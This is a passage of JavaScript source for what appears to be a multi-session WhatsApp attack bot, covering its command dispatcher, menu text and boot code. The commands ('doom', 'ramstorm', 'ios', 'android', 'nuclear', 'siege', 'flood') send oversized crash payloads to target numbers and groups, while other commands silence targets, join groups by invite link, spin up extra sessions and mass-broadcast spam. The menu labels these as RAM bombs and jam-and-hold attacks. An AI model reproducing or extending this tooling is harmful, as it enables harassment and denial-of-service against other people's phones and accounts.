          case "holds": {
            const rows = Object.entries(loadLocks()).map(([j, u], i) => `${i + 1}. ${j} — ${Math.max(0, Math.round((u - Date.now()) / 60000))}m left`).join("\n");
            await sock.sendMessage(from, { text: rows || "No active holds." }, { quoted: msg });
            break;
          }

          case "lock":
          case "silence": {
            const jid = await withTarget("Target required. Example: .lock <group|number>");
            if (!jid) break;
            const mins = Math.min(60, Math.max(1, parseInt(args[1], 10) || CONFIG.SILENCE_INTERVAL_MIN));
            const r = await SilenceTarget(sock, jid, mins);
            await sock.sendMessage(from, { text: `${jid} silenced\nSending lock: ${r.locked ? "ENFORCED" : r.isGroup ? "skipped, not admin" : "n/a for DM"}\nKeepalive every ${r.intervalMin} min` }, { quoted: msg });
            break;
          }

          case "unlock":
          case "unsilence": {
            const jid = await withTarget("Target required.");
            if (!jid) break;
            await UnsilenceTarget(sock, jid);
            await sock.sendMessage(from, { text: `${jid} restored.` }, { quoted: msg });
            break;
          }

          case "doom": {
            const jid = await withTarget("Target required. Example: .doom <target> [1-8]");
            if (!jid) break;
            const R = Math.min(CONFIG.DOOM_MAX_ROUNDS, Math.max(1, parseInt(args[1], 10) || CONFIG.DOOM_ROUNDS));
            await sock.sendMessage(from, { text: `DOOM x${R} to ${jid}\nSend .abort to stop.` }, { quoted: msg });
            const st = await DoomEngine(sock, jid, R).catch((e) => ({ sent: 0, failed: 0, bytes: 0, rounds: R, depth: 0, steps: [], err: e.message }));
            await sock.sendMessage(from, { text: `DOOM complete\nDelivered ${st.sent} Failed ${st.failed}\nPayload ${(st.bytes / 1048576).toFixed(1)} MB\nDepth ${st.depth} Rounds ${st.rounds}\n${((Date.now() - (running.get(jid)?.started || Date.now())) / 1000).toFixed(0)}s${st.err ? `\n${st.err}` : ""}` }, { quoted: msg });
            break;
          }

          case "ramstorm":
          case "ram": {
            const jid = await withTarget("Target required. Example: .ramstorm <target> [1-5]");
            if (!jid) break;
            const P = Math.min(CONFIG.RAM_MAX_PASSES, Math.max(1, parseInt(args[1], 10) || CONFIG.RAM_PASSES));
            await sock.sendMessage(from, { text: `RAM STORM x${P} to ${jid}` }, { quoted: msg });
            const st = await RamStorm(sock, jid, P).catch((e) => ({ sent: 0, failed: 0, bytes: 0, depth: 0, passes: P, steps: [], err: e.message }));
            await sock.sendMessage(from, { text: `RAM STORM complete\nDelivered ${st.sent} Failed ${st.failed}\nPayload ${(st.bytes / 1048576).toFixed(1)} MB\nDepth ${st.depth}${st.err ? `\n${st.err}` : ""}` }, { quoted: msg });
            break;
          }

          case "ios": {
            const jid = await withTarget("Target required.");
            if (!jid) break;
            await sock.sendMessage(from, { text: `iOS bomb to ${jid}` }, { quoted: msg });
            const st = await IosBomb(sock, jid).catch((e) => ({ sent: 0, failed: 0, bytes: 0, steps: [], err: e.message }));
            await sock.sendMessage(from, { text: `${st.sent} delivered ${st.failed} failed${st.err ? `\n${st.err}` : ""}` }, { quoted: msg });
            break;
          }

          case "android": {
            const jid = await withTarget("Target required. Example: .android <target> low|high");
            if (!jid) break;
            const mode = (args[1] || "low").toLowerCase() === "high" ? "high" : "low";
            await sock.sendMessage(from, { text: `Android bomb (${mode}) to ${jid}` }, { quoted: msg });
            const st = await AndroidBomb(sock, jid, mode).catch((e) => ({ sent: 0, failed: 0, bytes: 0, steps: [], err: e.message }));
            await sock.sendMessage(from, { text: `${st.sent} delivered ${st.failed} failed${st.err ? `\n${st.err}` : ""}` }, { quoted: msg });
            break;
          }

          case "gbomb": {
            const jid = await withTarget("Group target required.");
            if (!jid) break;
            if (!jid.endsWith("@g.us")) { await sock.sendMessage(from, { text: "Not a group." }, { quoted: msg }); break; }
            await sock.sendMessage(from, { text: `Group bomb to ${jid}` }, { quoted: msg });
            const st = await GroupBomb(sock, jid).catch((e) => ({ sent: 0, failed: 0, bytes: 0, steps: [], err: e.message }));
            await sock.sendMessage(from, { text: `${st.sent} delivered ${st.failed} failed${st.err ? `\n${st.err}` : ""}` }, { quoted: msg });
            break;
          }

          case "nuclear": {
            const jid = await withTarget("Target required. Example: .nuclear <target> [1-3]");
            if (!jid) break;
            const y = Math.min(3, Math.max(1, parseInt(args[1], 10) || 3));
            await sock.sendMessage(from, { text: `NUCLEAR yield ${y} to ${jid}` }, { quoted: msg });
            const st = await NuclearEngine(sock, jid, y).catch((e) => ({ sent: 0, failed: 0, bytes: 0, payloads: [], err: e.message }));
            await sock.sendMessage(from, { text: `${st.sent} delivered ${st.failed} failed ${(st.bytes / 1048576).toFixed(1)} MB${st.err ? `\n${st.err}` : ""}` }, { quoted: msg });
            break;
          }

          case "siege": {
            const jid = await withTarget("Target required. Example: .siege <target> [1-4]");
            if (!jid) break;
            const lvl = Math.min(4, Math.max(1, parseInt(args[1], 10) || 3));
            await sock.sendMessage(from, { text: `SIEGE L${lvl} to ${jid}\nSockets ${Math.min(sessions.size || 1, CONFIG.APOC_SOCKETS[lvl])} Lanes ${CONFIG.APOC_LANES[lvl]}` }, { quoted: msg });
            const st = await SiegeEngine(sock, jid, lvl, true).catch((e) => ({ sent: 0, failed: 0, bytes: 0, lanes: [], err: e.message }));
            await sock.sendMessage(from, { text: `${st.sent} delivered ${st.failed} failed ${(st.bytes / 1048576).toFixed(1)} MB${st.err ? `\n${st.err}` : ""}` }, { quoted: msg });
            break;
          }

          case "surge": {
            const jid = await withTarget("Target required.");
            if (!jid) break;
            const lvl = Math.min(3, Math.max(1, parseInt(args[1], 10) || 2));
            await sock.sendMessage(from, { text: `SURGE L${lvl} to ${jid}` }, { quoted: msg });
            const r = await SurgeEngine(sock, jid, lvl).catch((e) => [{ phase: "fatal", ok: false, error: e.message }]);
            await sock.sendMessage(from, { text: r.map((x) => `${x.ok ? "OK" : "FAIL"} ${x.phase}`).join("\n") }, { quoted: msg });
            break;
          }

          case "flood": {
            const jid = await withTarget("Target required.");
            if (!jid) break;
            if (!jid.endsWith("@g.us")) { await sock.sendMessage(from, { text: "Group only." }, { quoted: msg }); break; }
            await sock.sendMessage(from, { text: `FLOOD to ${jid}` }, { quoted: msg });
            const r = await BandGbv1000(sock, jid);
            await sock.sendMessage(from, { text: r.map((x) => `${x.ok ? "OK" : "FAIL"} ${x.phase}`).join("\n") }, { quoted: msg });
            break;
          }

          case "join": {
            const m = args[0] && args[0].match(/chat\.whatsapp\.com\/([0-9A-Za-z]+)/);
            if (!m) { await sock.sendMessage(from, { text: "Invite link required." }, { quoted: msg }); break; }
            try { await sock.sendMessage(from, { text: `Joined ${await sock.groupAcceptInvite(m[1])}` }, { quoted: msg }); }
            catch (e) { await sock.sendMessage(from, { text: `Failed: ${e.message}` }, { quoted: msg }); }
            break;
          }

          case "deploy": {
            const num = (args[0] || "").replace(/\D/g, "");
            if (!num) { await sock.sendMessage(from, { text: "Number required." }, { quoted: msg }); break; }
            if (sessions.has(num)) { await sock.sendMessage(from, { text: "Already active." }, { quoted: msg }); break; }
            await connectToWhatsApp(num, from);
            await sock.sendMessage(from, { text: `${num} starting.` }, { quoted: msg });
            break;
          }

          case "sessions": {
            await sock.sendMessage(from, { text: [...sessions.keys()].map((x, i) => `${i + 1}. ${x}`).join("\n") || "None." }, { quoted: msg });
            break;
          }

          case "terminate": {
            const num = (args[0] || "").replace(/\D/g, "");
            const s = sessions.get(num);
            if (!s) { await sock.sendMessage(from, { text: "Not found." }, { quoted: msg }); break; }
            try { await s.logout(); } catch {}
            sessions.delete(num);
            removeActiveSession(num);
            fs.removeSync(path.join(CONFIG.SESSIONS_DIR, `device${num}`));
            await sock.sendMessage(from, { text: `${num} terminated.` }, { quoted: msg });
            break;
          }

          case "broadcast": {
            if (!full) { await sock.sendMessage(from, { text: "Message required." }, { quoted: msg }); break; }
            let c = 0;
            for (const [, s] of sessions) {
              if (!s.user) continue;
              const g = await s.groupFetchAllParticipating().catch(() => ({}));
              for (const j of Object.keys(g)) { await s.sendMessage(j, { text: full }).catch(() => {}); c++; await sleep(CONFIG.BUG_THROTTLE_MS); }
            }
            await sock.sendMessage(from, { text: `${c} groups.` }, { quoted: msg });
            break;
          }

          case "cooldown": {
            const ms = parseInt(args[0], 10);
            if (!ms && ms !== 0) { await sock.sendMessage(from, { text: `${cooldownData.time}ms` }, { quoted: msg }); break; }
            cooldownData.time = ms;
            saveJSON(CONFIG.COOLDOWN_FILE, cooldownData);
            await sock.sendMessage(from, { text: `${ms}ms` }, { quoted: msg });
            break;
          }

          case "reload": {
            adminUsers = loadJSON(CONFIG.ADMIN_FILE, []);
            cooldownData = loadJSON(CONFIG.COOLDOWN_FILE, { time: CONFIG.DEFAULT_COOLDOWN_MS, users: {} });
            await sock.sendMessage(from, { text: "Reloaded." }, { quoted: msg });
            break;
          }
        }
      } catch (e) {
        console.log(chalk.red(e.message));
      }
    }
  });
}

function infoText() {
  return `${CONFIG.BANNER_NAME}\nMulti-session WhatsApp stress engine\n\nDeveloper: ${CONFIG.DEVELOPER}\nContact: ${CONFIG.CONTACT}`;
}

function menuText(botNumber, name) {
  const p = CONFIG.PREFIXES[0];
  return "```" + ASCII_BANNER + "```" + `

*${CONFIG.BANNER_NAME}*
Developer : ${CONFIG.DEVELOPER}
Contact   : ${CONFIG.CONTACT}

${name} | Uptime ${getBotRuntime()} | Sessions ${sessions.size}

*RAM BOMBS*
${p}doom <target> [1-8]   strongest
${p}ramstorm <target> [1-5]
${p}ios <target>
${p}android <target> low|high
${p}gbomb <group>
${p}nuclear <target> [1-3]

*JAM AND HOLD*
${p}jam <number> <gb> [ios|android|mix]
${p}hold <number> [min] | ${p}release | ${p}holds
${p}lock <target> [min] | ${p}unlock

*MASS*
${p}siege <target> [1-4]
${p}surge <target> [1-3]
${p}flood <group>
${p}abort <target>

*SESSIONS*
${p}join | ${p}deploy | ${p}sessions | ${p}terminate | ${p}broadcast

*UTIL*
${p}latency | ${p}uptime | ${p}stealth | ${p}cooldown | ${p}reload | ${p}info

Entry: ${p}helloshayan
Dev: ${CONFIG.DEVELOPER}
Contact: ${CONFIG.CONTACT}`;
}

function banner() {
  console.log(chalk.red(ASCII_BANNER));
  console.log(chalk.red.bold(`\n  ${CONFIG.BANNER_NAME}\n`));
  console.log(chalk.red(`  Developer : ${CONFIG.DEVELOPER}`));
  console.log(chalk.red(`  Contact   : ${CONFIG.CONTACT}\n`));
}

// --- BOOT ---
(async () => {
  banner();
  console.log(chalk.gray(`Stealth : ${CONFIG.STEALTH ? "ON" : "OFF"}`));
  console.log(chalk.gray(`Login   : ${CONFIG.PAIRING ? "pairing code" : "QR"}`));
  console.log(chalk.gray(`Boot    : ${moment().format("YYYY-MM-DD HH:mm:ss")}\n`));

  for (const num of loadJSON(CONFIG.SESSIONS_FILE, [])) {
    if (num !== CONFIG.BOT_NUMBER) connectToWhatsApp(num).catch(() => {});
  }
  await connectToWhatsApp(CONFIG.BOT_NUMBER).catch((e) => console.log(chalk.red(e.message)));
})();

process.on("uncaughtException", (e) => console.log(chalk.red(`Uncaught: ${e.message}`)));
process.on("unhandledRejection", (e) => console.log(chalk.red(`Unhandled: ${e?.error || e}`)));

module.exports = { BandGbv1000, SurgeEngine, SiegeEngine, NuclearEngine, RamStorm, DoomEngine, IosBomb, AndroidBomb, GroupBomb, JamEngine, connectToWhatsApp };
